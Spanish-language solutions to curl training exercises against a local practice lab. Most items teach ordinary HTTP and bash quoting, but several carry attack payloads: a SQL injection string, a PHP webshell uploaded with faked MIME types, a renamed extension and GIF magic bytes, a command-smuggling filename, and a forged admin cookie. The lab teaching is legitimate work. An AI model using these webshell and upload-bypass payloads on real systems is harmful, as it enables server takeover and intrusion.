# Soluciones de los 98 ejercicios de curl

Inténtalo antes con [los enunciados](Ejercicios_curl.md). Cada solución viene desmontada pieza a pieza.

## 1. Primeros pasos: pedir y leer

### 1. Tu primera petición

```bash
curl http://127.0.0.1:8080/
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `curl` | El programa cliente HTTP | Es tu navegador de terminal |
| `http://127.0.0.1:8080/` | La URL: esquema, máquina, puerto y ruta | El Dojo escucha en tu propio equipo, puerto 8080 |

**Qué buscar en la salida.** El menú con los 16 retos y los endpoints de práctica.

### 2. Guarda la URL en una variable

```bash
U=http://127.0.0.1:8080; curl $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `U=http://127.0.0.1:8080` | Crea la variable U | Sin espacios: es la sintaxis de asignación de bash |
| `;` | Separa dos comandos | Ejecuta uno detrás de otro |
| `$U/eco` | bash sustituye $U por su valor | curl recibe http://127.0.0.1:8080/eco ya montado |

**Qué buscar en la salida.** /eco te devuelve tu propia petición: método, ruta y cabeceras que envió curl.

**Errores típicos** (no son la solución):

```bash
U = http://127.0.0.1:8080
```

### 3. Silencio: la barra de progreso y -s

```bash
curl -s $U/eco | head -n 3
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-s` | Modo silencioso | Quita el medidor de progreso (y los mensajes de error, ojo) |
| `\|` | Tubería: la salida de curl entra en head | Encadenar herramientas |
| `head -n 3` | Muestra solo las 3 primeras líneas | Para leer lo importante |

**Qué buscar en la salida.** Solo 3 líneas limpias: Método, Ruta y Cabeceras.

**Errores típicos** (no son la solución):

```bash
curl $U/eco | head -n 3
```

### 4. Ver las cabeceras de la respuesta con -i

```bash
curl -i $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-i` | Incluye cabeceras de respuesta en la salida | Ver estado, Content-Type, Set-Cookie… |

**Qué buscar en la salida.** `HTTP/1.1 200 OK`, `Server:`, `Content-Type:`, una línea en blanco y el cuerpo.

### 5. Solo cabeceras: -I (HEAD)

```bash
curl -I $U/descarga/informe.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-I` | Método HEAD: solo cabeceras | Ver Content-Length y tipo sin bajar el fichero |

**Qué buscar en la salida.** Content-Length te dice el tamaño; no hay cuerpo.

### 6. Reto 01: -i frente a -I

```bash
curl -si $U/r01
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-s` | Silencioso | Salida limpia |
| `-i` | Muestra cabeceras manteniendo el GET | La flag va en X-Flag |

**Qué buscar en la salida.** Cabecera `X-Flag: FLAG{dojo-01-…}`.

**Errores típicos** (no son la solución):

```bash
curl -sI $U/r01
curl -s $U/r01
```

### 7. Guardar en un fichero: -o

```bash
curl -s $U/descarga/informe.txt -o informe.txt; cat informe.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-o informe.txt` | Guarda el cuerpo en el fichero | Evidencias, binarios, respuestas largas |
| `cat informe.txt` | Muestra el fichero | Comprobar que se guardó |

**Qué buscar en la salida.** El texto «Informe de prueba del dojo».

### 8. El nombre remoto: -O

```bash
rm -f informe.txt; curl -sO $U/descarga/informe.txt; ls
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-O` | Guarda con el nombre remoto | Descargas rápidas |
| `ls` | Lista el directorio | Comprobar el resultado |

**Qué buscar en la salida.** `informe.txt` aparece en el listado.

### 9. Solo el código de estado: -w

```bash
curl -s -o /dev/null -w '%{http_code}\n' $U/estado/404
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-o /dev/null` | Descarta el cuerpo | Solo nos interesa el código |
| `-w '%{http_code}\n'` | Imprime el código y un salto de línea | Entre comillas simples: % y \ llegan intactos a curl |

**Qué buscar en la salida.** Un único `404`.

### 10. Fallar en errores: -f y $?

```bash
curl -sf $U/estado/500; echo $?
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-f` | Falla con código 22 si HTTP ≥ 400 | Scripts que detectan errores |
| `echo $?` | Imprime el código de salida | 0 = bien, otro = error |

**Qué buscar en la salida.** `22`.

## 2. Ver lo que pasa: -v, redirecciones y --trace-ascii

### 11. Modo detallado: -v

```bash
curl -v $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-v` | Verbose: muestra petición y cabeceras de respuesta | Depurar: ver qué envía curl de verdad |

**Qué buscar en la salida.** `> GET /eco HTTP/1.1`, `> Host:`, `> User-Agent: curl/8.5.0`, `< HTTP/1.1 200 OK`.

### 12. stderr y 2>&1: filtrar -v con grep

```bash
curl -sv $U/eco 2>&1 | grep '^>'
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-sv` | Silencioso + detallado | Sin barra de progreso, con la conversación |
| `2>&1` | Redirige stderr (2) a stdout (1) | Para que la tubería reciba el -v |
| `grep '^>'` | Solo líneas que empiezan por > | Aislar la petición |

**Qué buscar en la salida.** Solo líneas `> …`.

**Errores típicos** (no son la solución):

```bash
curl -sv $U/eco | grep '^>'
```

### 13. Ver una redirección sin seguirla

```bash
curl -si $U/redirige/2
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-i` | Cabeceras de la respuesta | Location solo se ve en cabeceras |

**Qué buscar en la salida.** `HTTP/1.1 302 Found` y `Location: /redirige/1`.

### 14. Seguir redirecciones: -L

```bash
curl -sL $U/redirige/3
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-L` | Sigue las redirecciones | Llegar al destino final (login → panel) |

**Qué buscar en la salida.** «Fin de las redirecciones.»

### 15. Reto 02: la flag del salto intermedio

```bash
curl -siL $U/r02
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-i` | Cabeceras de cada respuesta | La flag está en una cabecera |
| `-L` | Sigue la redirección | Ver el camino completo |

**Qué buscar en la salida.** `X-Flag:` en el bloque del `302 Found`.

**Errores típicos** (no son la solución):

```bash
curl -sL $U/r02
```

### 16. --trace-ascii: los bytes que envías

```bash
curl -s --trace-ascii - -d nota=hola $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `--trace-ascii -` | Volcado de todo el tráfico en texto | Ver bytes exactos (=> enviado, <= recibido) |
| `-d nota=hola` | Cuerpo del POST | Lo verás en «Send data» |

**Qué buscar en la salida.** `=> Send data, 9 bytes` y `0000: nota=hola`.

### 17. Reto 16: -d @fichero se come los saltos de línea

```bash
printf 'linea1\nlinea2\nlinea3\n' > nota.txt; curl -s -H 'Content-Type: text/plain' --data-binary @nota.txt $U/r16
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `printf '…\n…' > nota.txt` | Crea el fichero con 3 líneas | printf interpreta \n; echo a secas no |
| `-H 'Content-Type: text/plain'` | Declara texto plano | Si no, curl dice x-www-form-urlencoded |
| `--data-binary @nota.txt` | Envía el fichero byte a byte | -d @ quitaría los saltos de línea |

**Qué buscar en la salida.** «Nota recibida byte a byte» y la flag.

**Errores típicos** (no son la solución):

```bash
printf 'linea1\nlinea2\nlinea3\n' > nota.txt; curl -s -H 'Content-Type: text/plain' -d @nota.txt $U/r16
```

### 18. Varias variables de -w

```bash
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' $U/redirige/1
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `%{http_code}` | Código de estado | — |
| `%{redirect_url}` | A dónde redirige | Sin tener que seguirla |

**Qué buscar en la salida.** `302 http://127.0.0.1:8080/redirige/0`

## 3. Métodos y cabeceras

### 19. Cambiar el método: -X

```bash
curl -s -X DELETE $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-X DELETE` | Método DELETE | Probar verbos que el navegador no usa |

**Qué buscar en la salida.** `Método: DELETE`

### 20. El error de «-X sin URL»

```bash
curl -i -X OPTIONS
curl -si -X OPTIONS $U/dav/
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-X OPTIONS` | Pregunta qué métodos se aceptan | — |
| `$U/dav/` | La URL que faltaba | Sin URL curl no sabe a quién preguntar |

**Qué buscar en la salida.** Primero `curl: (2) no URL specified`; después `Allow:` y `DAV: 1,2`.

### 21. Añadir una cabecera: -H

```bash
curl -s -H 'X-Pentest: heindall' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-H 'X-Pentest: heindall'` | Cabecera personalizada | Tokens, Origin, Content-Type, X-Forwarded-For… |

**Qué buscar en la salida.** `X-Pentest: heindall` en la lista de cabeceras.

**Errores típicos** (no son la solución):

```bash
curl -s -H X-Pentest: heindall $U/eco
```

### 22. Disfrazarse de navegador: -A

```bash
curl -s -A 'Mozilla/5.0 (X11; Linux x86_64)' $U/ua
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-A` | Cambia el User-Agent | Evadir filtros por cliente |

**Qué buscar en la salida.** «Navegador aceptado».

**Errores típicos** (no son la solución):

```bash
curl -s $U/ua
```

### 23. De dónde vienes: -e (Referer)

```bash
curl -s -e 'http://127.0.0.1:8080/admin' $U/referer
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-e URL` | Cabecera Referer | Saltar controles basados en el origen |

**Qué buscar en la salida.** «Vienes del panel /admin».

### 24. Sustituir una cabecera por defecto

```bash
curl -s -H 'Accept: application/json' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-H 'Accept: …'` | Reemplaza la cabecera Accept | APIs que responden distinto según Accept |

**Qué buscar en la salida.** Un solo Accept, el tuyo.

### 25. Quitar una cabecera

```bash
curl -s -H 'User-Agent:' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-H 'User-Agent:'` | Elimina la cabecera | Probar cómo reacciona el servidor sin ella |

**Qué buscar en la salida.** La lista de cabeceras ya no tiene User-Agent.

### 26. -X POST sobra (y -v te lo dice)

```bash
curl -v -X POST -d a=1 $U/eco
curl -s -d a=1 $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-d a=1` | Cuerpo; implica POST | No hace falta -X POST |

**Qué buscar en la salida.** `Note: Unnecessary use of -X or --request, POST is already inferred.`

### 27. Cabeceras con espacios: las comillas importan

```bash
curl -s -H 'X-Nota: dos palabras' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `'X-Nota: dos palabras'` | Un único argumento | Las comillas impiden que bash lo trocee |

**Qué buscar en la salida.** `X-Nota: dos palabras`.

**Errores típicos** (no son la solución):

```bash
curl -s -H X-Nota: dos palabras $U/eco
```

## 4. Enviar datos: -d, --data-urlencode y -G

### 28. Tu primer POST: -d

```bash
curl -s -d 'usuario=james' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-d` | Cuerpo de la petición | Formularios: login, búsqueda… |
| `usuario=james` | campo=valor | Formato de un formulario |

**Qué buscar en la salida.** `Método: POST`, `Content-Type: application/x-www-form-urlencoded` y el cuerpo.

### 29. Varios campos

```bash
curl -s -d 'usuario=james' -d 'clave=password1' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-d … -d …` | curl los une con & | Formularios con varios campos |

**Qué buscar en la salida.** `usuario=james&clave=password1`.

**Errores típicos** (no son la solución):

```bash
curl -s -d usuario=james&clave=password1 $U/eco
```

### 30. Reto 05: el & de tu valor

```bash
curl -s --data-urlencode 'q=a&b=c d+e%41' $U/r05
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `--data-urlencode` | Codifica el valor en URL | Caracteres especiales llegan intactos |
| `'q=a&b=c d+e%41'` | nombre=valor; se codifica solo el valor | Comillas simples: ni bash ni curl tocan nada |

**Qué buscar en la salida.** «Valor exacto recibido» y la flag.

**Errores típicos** (no son la solución):

```bash
curl -s -d 'q=a&b=c d+e%41' $U/r05
```

### 31. Espacios y símbolos: --data-urlencode

```bash
curl -s --data-urlencode 'html=<b>hola mundo</b>' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `--data-urlencode` | Codifica | Payloads XSS/SQLi sin romper el formulario |

**Qué buscar en la salida.** `html=%3Cb%3Ehola+mundo%3C%2Fb%3E`.

### 32. Datos en la URL: -G

```bash
curl -s -G --data-urlencode 'q=router wifi' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-G` | Datos a la query string, método GET | Buscadores, filtros, IDs |
| `--data-urlencode` | Codifica el valor | Espacio → + |

**Qué buscar en la salida.** `Ruta: /eco?q=router+wifi` y `Método: GET`.

### 33. Reto 06: inyección SQL por GET

```bash
curl -s -G --data-urlencode "filtro=' OR '1'='1' -- -" $U/r06
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-G` | GET con query string | El buscador solo acepta GET |
| `"filtro=…"` | Comillas dobles por fuera | El payload contiene comillas simples |

**Qué buscar en la salida.** La consulta SQL resultante y 42 filas.

**Errores típicos** (no son la solución):

```bash
curl -s --data-urlencode "filtro=' OR '1'='1' -- -" $U/r06
```

### 34. Un valor que empieza por @: --data-raw

```bash
curl -s --data-raw '@admin' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `--data-raw` | Como -d pero sin interpretar @ | Valores que empiezan por @ |

**Qué buscar en la salida.** Cuerpo de 6 bytes: `@admin`.

**Errores típicos** (no son la solución):

```bash
curl -s -d '@admin' $U/eco
```

### 35. Datos desde un fichero con --data-urlencode

```bash
echo 'hola & adiós' > msg.txt; curl -s --data-urlencode m@msg.txt $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `m@msg.txt` | Campo m con el contenido del fichero | Payloads largos sin pelearse con comillas |

**Qué buscar en la salida.** `m=hola+%26+adi%C3%B3s%0A`.

### 36. Conflicto: -d con -I

```bash
curl -I -d a=1 $U/eco
curl -si -d a=1 $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-i` | Cabeceras + cuerpo | Compatible con -d |

**Qué buscar en la salida.** `Warning: You can only select one HTTP request method!`

## 5. Bash: comillas, $ y variables

### 37. Simples frente a dobles

```bash
echo 'mi casa es $HOME'; echo "mi casa es $HOME"
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `'…$HOME'` | Literal | Sale $HOME tal cual |
| `"…$HOME"` | Expande la variable | Sale /home/kali |

**Qué buscar en la salida.** Una línea con `$HOME` y otra con `/home/kali`.

### 38. Variables dentro del cuerpo

```bash
USUARIO=james; curl -s -d "usuario=$USUARIO" $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `"usuario=$USUARIO"` | Comillas dobles: se expande | Reutilizar valores en bucles y cadenas |

**Qué buscar en la salida.** Cuerpo `usuario=james`.

**Errores típicos** (no son la solución):

```bash
USUARIO=james; curl -s -d 'usuario=$USUARIO' $U/eco
```

### 39. Reto 04: la webshell y el $

```bash
curl -s --data-urlencode 'payload=<?php system($_GET["c"]); ?>' $U/r04
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `'payload=…'` | Comillas simples por fuera | bash no expande $_GET |
| `["c"]` | Dobles por dentro | PHP acepta ambas; no cierran las simples |
| `--data-urlencode` | Codifica ;, ?, espacios… | Que el formulario no se rompa |

**Qué buscar en la salida.** «Payload intacto» y la flag.

**Errores típicos** (no son la solución):

```bash
curl -s -d "payload=<?php system($_GET["c"]); ?>" $U/r04
```

### 40. Una comilla simple dentro de simples

```bash
curl -s -d 'nombre=O'"'"'Brien' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `'nombre=O'` | Primer trozo literal | — |
| `"'"` | Una comilla simple entre dobles | — |
| `'Brien'` | Último trozo | bash los pega en un solo argumento |

**Qué buscar en la salida.** Cuerpo `nombre=O'Brien`.

### 41. Escapar $ dentro de dobles

```bash
curl -s -d "precio=\$5 y \$HOME literal" $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `\$` | Dólar literal dentro de dobles | Mezclar variables y $ literales |

**Qué buscar en la salida.** Cuerpo `precio=$5 y $HOME literal`.

**Errores típicos** (no son la solución):

```bash
curl -s -d "precio=$5 y $HOME literal" $U/eco
```

### 42. La ! de la historia de bash

```bash
curl -s -d 'clave=P@ss!word2' $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `'clave=P@ss!word2'` | Simples: ! literal | Contraseñas con ! son habituales |

**Qué buscar en la salida.** Cuerpo `clave=P@ss!word2`.

**Errores típicos** (no son la solución):

```bash
curl -s -d "clave=P@ss!word2" $U/eco
```

### 43. Sustitución de comandos: $(…)

```bash
B=$(echo -n 'admin:x' | base64); curl -s -H "Authorization: Basic $B" $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `$( … )` | Ejecuta y sustituye por su salida | Encadenar pasos |
| `echo -n` | Sin salto de línea final | Si no, codificas también \n |
| `"…$B"` | Dobles: se expande B | — |

**Qué buscar en la salida.** `Authorization: Basic YWRtaW46eA==`.

**Errores típicos** (no son la solución):

```bash
B=$(echo 'admin:x' | base64); curl -s -H "Authorization: Basic $B" $U/eco
```

### 44. Comandos largos en varias líneas

```bash
curl -s \
  -H 'X-A: 1' \
  -H 'X-B: 2' \
  $U/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `\ + salto` | Continuación de línea | Leer y editar comandos largos |

**Qué buscar en la salida.** `X-A: 1` y `X-B: 2`.

### 45. JSON roto por las comillas

```bash
curl -s --json '{"nombre":"james","edad":30}' $U/json/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `'{…}'` | Simples por fuera | Las dobles del JSON llegan intactas |
| `--json` | Cuerpo JSON + cabeceras | curl ≥ 7.82 |

**Qué buscar en la salida.** `nombre: texto` y `edad: número`.

**Errores típicos** (no son la solución):

```bash
curl -s --json "{"nombre":"james","edad":30}" $U/json/eco
```

## 6. JSON y APIs

### 46. Reto 13: JSON necesita su Content-Type

```bash
curl -s -H 'Content-Type: application/json' -d '{"usuario":"james","admin":true}' $U/r13/api
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-H 'Content-Type: application/json'` | Declara JSON | Si no, la API no lo parsea |
| `-d '{…}'` | El cuerpo JSON | Simples por fuera |
| `true` | Booleano JSON | "true" sería texto |

**Qué buscar en la salida.** `{"ok": true, "rol": "admin", "flag": …}`.

**Errores típicos** (no son la solución):

```bash
curl -s -d '{"usuario":"james","admin":true}' $U/r13/api
curl -s -H 'Content-Type: application/json' -d '{"usuario":"james","admin":"true"}' $U/r13/api
```

### 47. Tipos JSON

```bash
curl -s --json '{"nombre":"james","edad":30,"activo":true,"roles":["admin"]}' $U/json/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `"texto"` | Cadena | — |
| `30` | Número | Sin comillas |
| `true` | Booleano | Sin comillas |
| `[…]` | Lista | — |

**Qué buscar en la salida.** texto, número, booleano y lista.

### 48. Login en una API

```bash
curl -s --json '{"usuario":"james","clave":"password1"}' $U/api/login
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `--json` | JSON + Content-Type + Accept | — |

**Qué buscar en la salida.** `"token": "eyJ…"`.

### 49. Guardar el token en una variable

```bash
TOKEN=$(curl -s --json '{"usuario":"james","clave":"password1"}' $U/api/login | grep -oP '"token": "\K[^"]+'); echo $TOKEN
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `TOKEN=$( … )` | Guarda la salida | — |
| `grep -oP` | Solo la coincidencia, PCRE | — |
| `\K` | Olvida lo anterior | Te quedas solo con el valor |

**Qué buscar en la salida.** Solo `eyJ…dojo-firma`.

### 50. Usar el token: Authorization: Bearer

```bash
TOKEN=$(curl -s --json '{"usuario":"james","clave":"password1"}' $U/api/login | jq -r .token); curl -s -H "Authorization: Bearer $TOKEN" $U/api/perfil
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `Authorization: Bearer` | Esquema de token | JWT y tokens opacos |
| `"…$TOKEN"` | Dobles: expande | Con simples enviarías el texto '$TOKEN' |

**Qué buscar en la salida.** `"rol": "analista"`.

**Errores típicos** (no son la solución):

```bash
curl -s -H 'Authorization: Bearer $TOKEN' $U/api/perfil
```

### 51. Extraer un campo con jq

```bash
TOKEN=$(curl -s --json '{"usuario":"james","clave":"password1"}' $U/api/login | jq -r .token); curl -s -H "Authorization: Bearer $TOKEN" $U/api/perfil | jq -r .rol
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `jq -r .rol` | Extrae rol sin comillas | Encadenar respuestas JSON |

**Qué buscar en la salida.** `analista`.

### 52. JSON desde un fichero

```bash
echo '{"nombre":"ana"}' > datos.json; curl -s --json @datos.json $U/json/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `@datos.json` | Lee el cuerpo del fichero | Payloads grandes o con comillas complicadas |

**Qué buscar en la salida.** `nombre: texto ("ana")`.

### 53. Diagnosticar un JSON inválido

```bash
curl -s --json '{"a":1,}' $U/json/eco
curl -s --json '{"a":1}' $U/json/eco
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `{"a":1}` | JSON válido | — |

**Qué buscar en la salida.** `Illegal trailing comma before end of object`.

## 7. Autenticación

### 54. Explorar el backup

```bash
curl -s $U/r03/backup/; curl -s $U/r03/backup/app.sql; curl -s $U/r03/backup/htpasswd.bak
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `/r03/backup/` | Índice del directorio | Ver qué hay |
| `app.sql` | Usuarios de la app (email) | — |
| `htpasswd.bak` | Usuarios de Apache (usuario) | Otro almacén distinto |

**Qué buscar en la salida.** El email `admin@dojo.test`, la clave y el usuario `admin` del htpasswd.

### 55. Reto 03: Basic Auth con -u

```bash
curl -s -u 'admin:Tr0pic@l$un' $U/r03/private
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-u` | Credenciales Basic | curl las codifica en base64 |
| `'admin:…'` | Simples | El $un se quedaría vacío con dobles |

**Qué buscar en la salida.** «Bienvenido a la zona privada» y la flag.

**Errores típicos** (no son la solución):

```bash
curl -s -u "admin:Tr0pic@l$un" $U/r03/private
curl -s -u 'admin@dojo.test:Tr0pic@l$un' $U/r03/private
```

### 56. -u sin contraseña

```bash
curl -s -u admin $U/r03/private
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-u admin` | Solo usuario | curl pide la clave de forma interactiva |

**Qué buscar en la salida.** `Enter host password for user 'admin':`

### 57. Decodificar una cabecera Basic

```bash
echo 'YWRtaW46VHIwcGljQGwkdW4=' | base64 -d
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `base64 -d` | Decodifica | Base64 no es cifrado |

**Qué buscar en la salida.** `admin:Tr0pic@l$un`.

### 58. Bearer con --oauth2-bearer

```bash
curl -s --oauth2-bearer eyJhbGciOiJIUzI1NiJ9.eyJ1c3VhcmlvIjoiamFtZXMifQ.dojo-firma $U/api/perfil
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `--oauth2-bearer` | Cabecera Bearer automática | — |

**Qué buscar en la salida.** `"rol": "analista"`.

## 8. Cookies y sesiones

### 59. Ver Set-Cookie

```bash
curl -si "$U/cookies/pon?tema=oscuro"
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-i` | Cabeceras | Set-Cookie es una cabecera |
| `"…?tema=oscuro"` | URL entre comillas | Con varios parámetros, & lanzaría el comando en segundo plano |

**Qué buscar en la salida.** `Set-Cookie: tema=oscuro; Path=/`.

### 60. Enviar una cookie a mano: -b

```bash
curl -s -b 'tema=oscuro' $U/cookies/ver
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-b 'tema=oscuro'` | Cabecera Cookie | Reutilizar o forjar cookies |

**Qué buscar en la salida.** `tema = oscuro`.

### 61. Varias cookies

```bash
curl -s -b 'tema=oscuro; idioma=es' $U/cookies/ver
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `'a=1; b=2'` | Varias cookies en una cabecera | Sin comillas, bash cortaría en el ; |

**Qué buscar en la salida.** Las dos cookies.

**Errores típicos** (no son la solución):

```bash
curl -s -b tema=oscuro; idioma=es $U/cookies/ver
```

### 62. El tarro de cookies: -c

```bash
curl -s -c jar.txt "$U/cookies/pon?sesion=abc"; cat jar.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-c jar.txt` | Guarda las cookies recibidas | Mantener sesión entre comandos |
| `cat jar.txt` | Ver el tarro | Columnas separadas por tabulador |

**Qué buscar en la salida.** Una línea `127.0.0.1 … sesion abc`.

### 63. Reenviar el tarro: -b fichero

```bash
curl -s -c jar.txt "$U/cookies/pon?sesion=abc" >/dev/null; curl -s -b jar.txt $U/cookies/ver
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-b jar.txt` | Envía las cookies del tarro | La sesión «sigue viva» |

**Qué buscar en la salida.** `sesion = abc`.

### 64. Reto 12: -b y -c juntos

```bash
curl -s -b j.txt -c j.txt -d 'usuario=james&clave=password1' $U/r12/login; curl -s -b j.txt -c j.txt $U/r12/panel; curl -s -b j.txt -c j.txt $U/r12/flag
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-b j.txt` | Envía lo que hay en el tarro | — |
| `-c j.txt` | Guarda lo nuevo | Sin esto pierdes la cookie paso |

**Qué buscar en la salida.** «Sesión completa» y la flag.

**Errores típicos** (no son la solución):

```bash
curl -s -c k.txt -d 'usuario=james&clave=password1' $U/r12/login; curl -s -b k.txt $U/r12/panel; curl -s -b k.txt $U/r12/flag
```

### 65. Leer una cookie de sesión

```bash
curl -si -d 'usuario=james&clave=password1' $U/galleta/login | grep -i set-cookie
echo 'eyJsb2dnZWRfaW4iOiB0cnVlLCAiYWRtaW4iOiBmYWxzZX0=' | base64 -d
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `grep -i set-cookie` | Solo la cabecera de la cookie | -i: sin distinguir mayúsculas |
| `base64 -d` | Decodifica el valor | — |

**Qué buscar en la salida.** `{"logged_in": true, "admin": false}`.

### 66. Forjar la cookie de administrador

```bash
F=$(echo -n '{"logged_in": true, "admin": true}' | base64); curl -s -b "session=$F" $U/galleta/admin
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `echo -n` | Sin \n final | Si no, cambia el base64 |
| `-b "session=$F"` | Envía la cookie forjada | Dobles: expande $F |

**Qué buscar en la salida.** «Panel de administración» y la flag.

### 67. CSRF: GET → _token → POST

```bash
T=$(curl -s -c c.txt $U/csrf/form | grep -oP 'name="_token" value="\K[^"]+'); curl -s -b c.txt -d "_token=$T" -d 'email=yo@dojo.test' $U/csrf/perfil
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-c c.txt` | Guarda la cookie de sesión | El token es de ESA sesión |
| `grep -oP '…\K[^"]+'` | Saca el valor del token | — |
| `-b c.txt` | Misma sesión en el POST | Sin ella: 403 |
| `"_token=$T"` | Envía el token | Dobles para expandir T |

**Qué buscar en la salida.** «Email cambiado» y la flag.

## 9. Subir ficheros con -F

### 68. Un formulario multipart

```bash
curl -s -F 'nombre=heindall' $U/subir
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-F` | Parte multipart | Formularios de subida |

**Qué buscar en la salida.** `campo «nombre» = "heindall"`.

### 69. Subir un fichero: @

```bash
echo hola > t.txt; curl -s -F 'file=@t.txt' $U/subir
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `@t.txt` | Adjunta el fichero | Sin @ enviarías el texto «t.txt» |

**Qué buscar en la salida.** `fichero «t.txt» · Content-Type text/plain`.

**Errores típicos** (no son la solución):

```bash
curl -s -F 'file=t.txt' $U/subir
```

### 70. Crear la webshell (comillas otra vez)

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php; cat shell.php
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `echo '…'` | Texto literal | — |
| `> shell.php` | Redirige a fichero | Crea o sobrescribe |

**Qué buscar en la salida.** `<?php system($_GET["cmd"]); ?>`.

**Errores típicos** (no son la solución):

```bash
echo "<?php system($_GET["cmd"]); ?>" > shell.php; cat shell.php
```

### 71. Falsear el tipo: ;type=

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php; curl -s -F 'file=@shell.php;type=image/jpeg' $U/subir
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `;type=image/jpeg` | MIME declarado | El servidor no lo comprueba |

**Qué buscar en la salida.** `fichero «shell.php» · Content-Type image/jpeg`.

### 72. Cambiar el nombre: ;filename=

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php; curl -s -F 'file=@shell.php;filename=shell.phtml' $U/subir
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `;filename=` | Nombre declarado | Saltar listas negras de extensiones |

**Qué buscar en la salida.** `fichero «shell.phtml»`.

### 73. Reto 14: el ; dentro de filename=

```bash
echo hola > t.txt; curl -s -F 'file=@t.txt;filename="a.txt;id;#"' $U/r14/upload
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `'…'` | Simples fuera | bash no interpreta ; ni # |
| `"a.txt;id;#"` | Dobles dentro | curl no corta en los ; |

**Qué buscar en la salida.** «Nombre recibido intacto» y la flag.

**Errores típicos** (no son la solución):

```bash
echo hola > t.txt; curl -s -F 'file=@t.txt;filename=a.txt;id;#' $U/r14/upload
```

### 74. El contenido como valor: <

```bash
echo hola > t.txt; curl -s -F 'nota=<t.txt' $U/subir
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `<t.txt` | Contenido como valor | Sin nombre de fichero |

**Qué buscar en la salida.** `campo «nota» = "hola\n"`.

### 75. Valores que empiezan por @: --form-string

```bash
curl -s --form-string 'usuario=@admin' $U/subir
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `--form-string` | Valor literal | Datos no confiables |

**Qué buscar en la salida.** `campo «usuario» = "@admin"`.

**Errores típicos** (no son la solución):

```bash
curl -s -F 'usuario=@admin' $U/subir
```

### 76. Magic bytes: GIF89a

```bash
printf 'GIF89a;<?php system($_GET["c"]); ?>' > img.php; curl -s -F 'file=@img.php;type=image/gif' $U/subir
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `GIF89a;` | Cabecera de un GIF | Pasa el filtro de magic bytes |
| `;type=image/gif` | MIME coherente | — |

**Qué buscar en la salida.** `contenido "GIF89a;<?php …"`.

